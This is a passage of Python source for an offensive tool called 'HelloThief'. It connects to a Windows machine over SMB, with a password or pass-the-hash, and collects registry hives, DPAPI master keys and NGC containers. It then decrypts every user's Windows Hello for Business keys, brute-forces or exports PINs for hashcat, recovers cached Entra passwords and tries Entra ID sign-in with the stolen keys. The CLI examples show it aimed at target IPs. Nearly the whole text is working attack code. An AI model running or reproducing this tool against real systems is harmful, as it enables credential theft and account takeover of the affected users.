    system_hive = os.path.join(loot_dir, 'SYSTEM')
    security_hive = os.path.join(loot_dir, 'SECURITY')

    for path, name in [(ngc_dir, 'NGC'), (crypto_dir, 'CryptoKeys'), (mk_dir, 'MasterKeys'),
                       (system_hive, 'SYSTEM'), (security_hive, 'SECURITY')]:
        if not os.path.exists(path):
            sys.exit(f'[-] Missing artifact: {path}')

    # Optional directories (warn but don't fail)
    for path, name in [('MachineCryptoKeys', 'Machine CNG keys'), ('SystemMasterKeys', 'System-scope master keys')]:
        full = os.path.join(loot_dir, path)
        if not os.path.exists(full):
            print(f'[!] Missing optional artifact: {full} ({name}) — device RSA key extraction will be skipped')

    return process_artifacts(ngc_dir, crypto_dir, mk_dir, system_hive, security_hive, args)


def run_remote(args):
    """Run in remote mode — collect artifacts via SMB then process."""
    loot_dir = args.output or tempfile.mkdtemp(prefix='hellothief_')
    print(f'[*] Loot directory: {loot_dir}')

    collector = SMBCollector(
        target=args.target,
        username=args.username,
        password=args.password or '',
        domain=args.domain or '',
        lmhash=args.lmhash or '',
        nthash=args.nthash or ''
    )

    try:
        collector.connect()
        collector.collect(loot_dir)
    finally:
        collector.disconnect()

    ngc_dir = os.path.join(loot_dir, 'Ngc')
    crypto_dir = os.path.join(loot_dir, 'CryptoKeys')
    mk_dir = os.path.join(loot_dir, 'MasterKeys')
    system_hive = os.path.join(loot_dir, 'SYSTEM')
    security_hive = os.path.join(loot_dir, 'SECURITY')

    return process_artifacts(ngc_dir, crypto_dir, mk_dir, system_hive, security_hive, args)


def _derive_user_id(container, auth_key_name):
    """Derive a short user identifier for file naming."""
    if auth_key_name:
        parts = auth_key_name.split('/')
        if len(parts) >= 3:
            return parts[2][:8]
    sid = container.get('sid', '')
    if sid and sid != 'unknown':
        return sid.split('-')[-1]
    return container['guid'].strip('{}')[:8]


def process_artifacts(ngc_dir, crypto_dir, mk_dir, system_hive, security_hive, args):
    """Core processing: parse NGC, decrypt master keys, extract WHfB keys for ALL users."""

    loot_dir = os.path.dirname(ngc_dir)

    # Step 1: Decrypt system master keys
    master_keys = decrypt_system_master_keys(mk_dir, system_hive, security_hive)
    if not master_keys:
        sys.exit('[-] No master keys decrypted. Cannot proceed.')

    # Step 2: Parse NGC containers
    print('\n[*] Parsing NGC containers...')
    parser = NGCParser(ngc_dir)
    containers = parser.parse()

    if not containers:
        sys.exit('[-] No NGC containers found')

    # Step 3: Extract device-level keys once (shared across all users)
    device_rsa_pem = None
    device_cert = None
    device_cert_der = None
    transport_keys = {}
    certs_dir = os.path.join(loot_dir, 'Certs')
    machine_crypto = os.path.join(loot_dir, 'MachineCryptoKeys')
    sys_mk_dir = os.path.join(loot_dir, 'SystemMasterKeys')

    print('\n[*] Extracting device transport keys...')
    transport_keys = extract_transport_keys(crypto_dir, master_keys)
    if transport_keys:
        for kid, tk in transport_keys.items():
            from cryptography.hazmat.primitives import serialization as _ser
            tk_pem_path = os.path.join(loot_dir, f'transport_{kid}.pem')
            with open(tk_pem_path, 'wb') as f:
                f.write(tk.private_bytes(
                    encoding=_ser.Encoding.PEM,
                    format=_ser.PrivateFormat.PKCS8,
                    encryption_algorithm=_ser.NoEncryption()
                ))
            print(f'[+] Transport key saved: {tk_pem_path}')
    else:
        print('[!] No transport keys found')

    if os.path.exists(machine_crypto) and os.listdir(machine_crypto):
        print('\n[*] Extracting device RSA key...')
        device_rsa_pem, device_cert, device_cert_der = extract_device_rsa_key(
            machine_crypto, sys_mk_dir, system_hive, security_hive, certs_dir
        )
        if device_rsa_pem:
            dev_key_path = os.path.join(loot_dir, 'device_rsa.pem')
            with open(dev_key_path, 'wb') as f:
                f.write(device_rsa_pem)
            print(f'[+] Device RSA key saved: {dev_key_path}')

    # Step 4: Process each NGC container (per-user)
    results = []
    first_auth_key_written = False

    for container in containers:
        print(f'\n{"="*60}')
        print(f'[+] NGC Container: {container["guid"]}')
        print(f'[+] User SID: {container.get("sid", "unknown")}')
        print(f'[+] Provider: {container.get("provider", "unknown")}')

        if 'Platform Crypto' in container.get('provider', ''):
            print('[-] TPM-backed key — cannot extract remotely. Skipping.')
            continue

        key_guid, input_data = parser.get_protector_key_guid(container)
        if not key_guid:
            print('[-] No software protector key GUID found — skipping')
            continue

        print(f'[+] Protector Key GUID: {key_guid}')
        print(f'[+] InputData: {len(input_data)} bytes')

        vault_key_guid = parser.get_vault_key_guid(container)
        if vault_key_guid:
            print(f'[+] Vault Key GUID: {vault_key_guid}')

        auth_key_guid, auth_key_name = parser.get_auth_key_guid(container)
        user_id = _derive_user_id(container, auth_key_name)

        # Decrypt protector key
        print(f'\n[*] Decrypting WHfB protector key...')
        hash_path = os.path.join(loot_dir, f'whfb_pin_{user_id}.hc28100')
        cleartext = decrypt_ngc_key(
            crypto_dir, key_guid, master_keys,
            pin=args.pin, salt_hex=None, rounds=None,
            brute_force=getattr(args, 'pin_brute', False),
            pin_length=getattr(args, 'pin_length', 4),
            hashcat_only=getattr(args, 'hashcat_only', False),
            hash_file_path=hash_path,
            pin_complex=getattr(args, 'pin_complex', False),
            pin_wordlist=getattr(args, 'pin_wordlist', None)
        )

        if cleartext is None:
            if getattr(args, 'hashcat_only', False):
                print(f'[+] Hashcat hash exported for user {user_id}')
                results.append({
                    'container': container['guid'], 'user_id': user_id,
                    'sid': container.get('sid', 'unknown'),
                    'status': 'hashcat_exported', 'hash_file': hash_path,
                })
            else:
                print('[-] Failed to decrypt WHfB key')
                results.append({
                    'container': container['guid'], 'user_id': user_id,
                    'sid': container.get('sid', 'unknown'),
                    'status': 'failed',
                })
            continue

        # Parse & export protector RSA key
        rsa_key = parse_rsa2_blob(cleartext)
        pem_path = args.output_pem or os.path.join(loot_dir, f'whfb_{container["guid"]}.pem')
        export_pem(rsa_key, pem_path)

        # Decrypt InputData → auth key, vault key, password
        recovered_password = None
        auth_rsa_key = None
        if input_data:
            print('\n[*] Decrypting protector InputData...')
            cipher = PKCS1_v1_5.new(rsa_key)
            try:
                decrypted_input = cipher.decrypt(input_data, b'')
                if decrypted_input and len(decrypted_input) >= 96:
                    decrypt_pin, sign_pin = parse_decrypt_pin(decrypted_input)
                    print(f'[+] DecryptPIN: {decrypt_pin.hex().upper()}')
                    print(f'[+] SignPIN:    {sign_pin.hex().upper()}')

                    if auth_key_guid:
                        print(f'\n[*] Decrypting authentication key with SignPIN...')
                        print(f'[+] Auth key: {auth_key_name}')
                        print(f'[+] Auth key GUID: {auth_key_guid}')
                        auth_cleartext = decrypt_ngc_key(
                            crypto_dir, auth_key_guid, master_keys,
                            pin=sign_pin.hex(), salt_hex=None, rounds=None
                        )
                        if auth_cleartext:
                            auth_rsa_key = parse_rsa2_blob(auth_cleartext)
                            auth_pem_path = os.path.join(loot_dir, f'auth_key_{user_id}.pem')
                            export_pem(auth_rsa_key, auth_pem_path)
                            if not first_auth_key_written:
                                export_pem(auth_rsa_key, os.path.join(loot_dir, 'auth_key.pem'))
                                first_auth_key_written = True
                        else:
                            print('[-] Failed to decrypt authentication key')
                    else:
                        print('[!] No login.windows.net authentication key found in NGC items')

                    if vault_key_guid and getattr(args, 'recover_password', False):
                        print(f'\n[*] Decrypting vault key with DecryptPIN...')
                        vault_cleartext = decrypt_ngc_key(
                            crypto_dir, vault_key_guid, master_keys,
                            pin=decrypt_pin.hex(), salt_hex=None, rounds=None
                        )
                        if vault_cleartext:
                            vault_rsa = parse_rsa2_blob(vault_cleartext)
                            vault_pem_path = os.path.join(loot_dir, f'vault_key_{user_id}.pem')
                            export_pem(vault_rsa, vault_pem_path)

                            print(f'\n[*] Recovering cached Entra password...')
                            recovered_password = recover_cached_password(
                                vault_rsa, loot_dir, mk_dir, system_hive, security_hive,
                                user_sid=container.get('sid')
                            )
                            if recovered_password:
                                pwd_path = os.path.join(loot_dir, f'recovered_password_{user_id}.txt')
                                with open(pwd_path, 'w') as f:
                                    f.write(recovered_password)
                                print(f'[+] Password saved to: {pwd_path}')
                else:
                    print('[-] InputData decryption produced unexpected output')
            except Exception as e:
                print(f'[-] InputData decryption error: {e}')

        # Attempt Entra auth
        whfb_auth_key = auth_rsa_key if auth_rsa_key else rsa_key
        if getattr(args, 'username_entra', None):
            if auth_rsa_key:
                print(f'\n[*] Using authentication key for Entra auth')
            else:
                print(f'\n[!] No auth key found — falling back to protector key')
            auth_ok = attempt_entra_auth(whfb_auth_key, args.username_entra, transport_keys, certs_dir,
                                         device_rsa_pem, device_cert, device_cert_der)

            if not auth_ok and recovered_password:
                print('\n[*] WHfB key auth failed — trying password-based PRT with recovered password...')
                attempt_password_prt(args.username_entra, recovered_password,
                                     device_rsa_pem, device_cert, device_cert_der,
                                     transport_keys, certs_dir, loot_dir)

        results.append({
            'container': container['guid'], 'user_id': user_id,
            'sid': container.get('sid', 'unknown'),
            'entra_binding': auth_key_name or 'none',
            'status': 'extracted',
            'auth_key': f'auth_key_{user_id}.pem' if auth_rsa_key else None,
            'protector_key': f'whfb_{container["guid"]}.pem',
            'password_recovered': bool(recovered_password),
        })
        print(f'\n[+] WHfB key extraction complete for user {user_id}')

    # Summary
    if results:
        print(f'\n{"="*60}')
        print(f'  EXTRACTION SUMMARY — {len(results)} user(s) processed')
        print(f'{"="*60}')
        for r in results:
            icon = '[+]' if r['status'] == 'extracted' else '[!]' if r['status'] == 'hashcat_exported' else '[-]'
            print(f'\n{icon} User {r["user_id"]} (SID: {r["sid"]})')
            print(f'    Container:  {r["container"]}')
            print(f'    Status:     {r["status"]}')
            if r['status'] == 'extracted':
                if r.get('auth_key'):
                    print(f'    Auth key:   {r["auth_key"]}')
                print(f'    Protector:  {r["protector_key"]}')
                if r.get('entra_binding', 'none') != 'none':
                    print(f'    Entra bind: {r["entra_binding"]}')
                if r.get('password_recovered'):
                    print(f'    Password:   RECOVERED')
            elif r['status'] == 'hashcat_exported':
                print(f'    Hash file:  {r.get("hash_file", "?")}')
                mask = '?a?a?a?a?a?a?a?a' if getattr(args, 'pin_complex', False) else '?d?d?d?d?d?d?d?d'
                print(f'    Crack with: hashcat -m 28100 {r.get("hash_file", "?")} -a 3 {mask}')

    return any(r['status'] in ('extracted', 'hashcat_exported') for r in results)


def main():
    print(BANNER)

    parser = argparse.ArgumentParser(
        description='HelloThief — Remote Windows Hello for Business Key Extraction',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  Remote extraction with password:
    %(prog)s remote -t 192.168.1.10 -u Administrator -p 'Password123'

  Remote extraction with NTLM hash:
    %(prog)s remote -t 192.168.1.10 -u Administrator --nthash aad3b435...

  Remote extraction with PIN:
    %(prog)s remote -t 192.168.1.10 -u Administrator -p 'Pass' --pin 1397

  Remote with brute force PIN:
    %(prog)s remote -t 192.168.1.10 -u Administrator -p 'Pass' --pin-brute

  Offline mode (already collected artifacts):
    %(prog)s offline --loot-dir ./loot --pin 1397

  With Entra auth attempt:
    %(prog)s remote -t 10.0.0.5 -u admin -p 'Pass' --pin 1234 --entra-user user@tenant.onmicrosoft.com
        """
    )

    subparsers = parser.add_subparsers(dest='mode', required=True)

    # Remote mode
    remote_parser = subparsers.add_parser('remote', help='Collect and process remotely via SMB')
    remote_parser.add_argument('-t', '--target', required=True, help='Target IP or hostname')
    remote_parser.add_argument('-u', '--username', required=True, help='SMB username (local admin)')
    remote_parser.add_argument('-p', '--password', default='', help='SMB password')
    remote_parser.add_argument('-d', '--domain', default='', help='Domain (optional)')
    remote_parser.add_argument('--lmhash', default='', help='LM hash for pass-the-hash')
    remote_parser.add_argument('--nthash', default='', help='NT hash for pass-the-hash')
    remote_parser.add_argument('-o', '--output', help='Output directory for loot (default: temp)')
    remote_parser.add_argument('--pin', help='WHfB PIN (if known)')
    remote_parser.add_argument('--pin-brute', action='store_true', help='Brute force PIN (use with --pin-length)')
    remote_parser.add_argument('--pin-length', type=int, default=4, help='PIN length for brute force (default: 4)')
    remote_parser.add_argument('--pin-complex', action='store_true', help='Brute force with alphanumeric charset (a-z, A-Z, 0-9)')
    remote_parser.add_argument('--pin-wordlist', help='Wordlist file for PIN brute force (one PIN per line)')
    remote_parser.add_argument('--hashcat-only', action='store_true', help='Export hashcat hash only, no brute force')
    remote_parser.add_argument('--output-pem', help='Output path for extracted PEM key')
    remote_parser.add_argument('--recover-password', action='store_true', help='Attempt cached password recovery')
    remote_parser.add_argument('--entra-user', dest='username_entra', help='Entra ID UPN for auth attempt')

    # Offline mode
    offline_parser = subparsers.add_parser('offline', help='Process already-collected artifacts')
    offline_parser.add_argument('--loot-dir', required=True, help='Directory with collected artifacts')
    offline_parser.add_argument('--pin', help='WHfB PIN (if known)')
    offline_parser.add_argument('--pin-brute', action='store_true', help='Brute force PIN (use with --pin-length)')
    offline_parser.add_argument('--pin-length', type=int, default=4, help='PIN length for brute force (default: 4)')
    offline_parser.add_argument('--pin-complex', action='store_true', help='Brute force with alphanumeric charset (a-z, A-Z, 0-9)')
    offline_parser.add_argument('--pin-wordlist', help='Wordlist file for PIN brute force (one PIN per line)')
    offline_parser.add_argument('--hashcat-only', action='store_true', help='Export hashcat hash only, no brute force')
    offline_parser.add_argument('--output-pem', help='Output path for extracted PEM key')
    offline_parser.add_argument('--recover-password', action='store_true', help='Attempt cached password recovery')
    offline_parser.add_argument('--entra-user', dest='username_entra', help='Entra ID UPN for auth attempt')

    args = parser.parse_args()

    if args.mode == 'remote':
        success = run_remote(args)
    elif args.mode == 'offline':
        success = run_offline(args)
    else:
        parser.print_help()
        sys.exit(1)

    if success:
        print('\n[+] Done. WHfB key extracted successfully.')
    else:
        print('\n[-] WHfB key extraction failed.')
        sys.exit(1)


if __name__ == '__main__':
    main()
